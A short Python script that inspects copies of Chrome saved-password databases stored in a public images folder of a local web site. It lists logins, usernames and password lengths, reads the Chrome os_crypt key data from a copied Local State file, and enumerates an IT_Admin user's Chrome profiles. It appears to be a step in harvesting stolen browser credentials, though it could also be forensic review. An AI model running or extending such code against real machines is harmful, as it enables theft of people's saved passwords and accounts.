import sqlite3, os, json, glob
base = r'C:\laragon\www\mch\public\images\passengers\_x'
fs = sorted([f for f in os.listdir(base) if f.startswith('ld_') and f.endswith('.db')])
print('FILES', fs)
for f in fs:
    p = os.path.join(base, f)
    try:
        c = sqlite3.connect(p)
        n = c.execute('select count(*) from logins').fetchone()[0]
        sch = c.execute("select sql from sqlite_master where name='logins'").fetchone()
        cols = [d[1] for d in c.execute('pragma table_info(logins)').fetchall()]
        rows = c.execute('select signon_realm, username_value, scheme, length(password_value), blacklisted_by_user from logins order by length(password_value) desc limit 6').fetchall()
        print('==', f, 'n=', n)
        print('  cols:', cols)
        for r in rows: print('  ', r)
    except Exception as e:
        print('==', f, 'ERR', e)
print('SCHEMA_DEFAULT', sqlite3.connect(os.path.join(base,'ld_c0.db')).execute("select sql from sqlite_master where name='logins'").fetchone()[0])
ls = json.load(open(os.path.join(base,'ls_chrome.json')))
oc = ls.get('os_crypt', {})
print('OSCRYPT', {k: (len(v) if isinstance(v,str) else v) for k,v in oc.items()})
uc = r'C:\Users\IT_Admin\AppData\Local\Google\Chrome\User Data'
print('PROFILES', [d for d in os.listdir(uc) if d.startswith('Profile') or d=='Default'])
for d in ['Default'] + ['Profile %d' % i for i in range(1,7)]:
    ld = os.path.join(uc, d, 'Login Data')
    print('LOGINDATA', d, os.path.exists(ld), os.path.getsize(ld) if os.path.exists(ld) else -1)
print('CHROME_VER', open(r'C:\Program Files\Google\Chrome\Application\chrome.exe','rb').read(0) is not None)
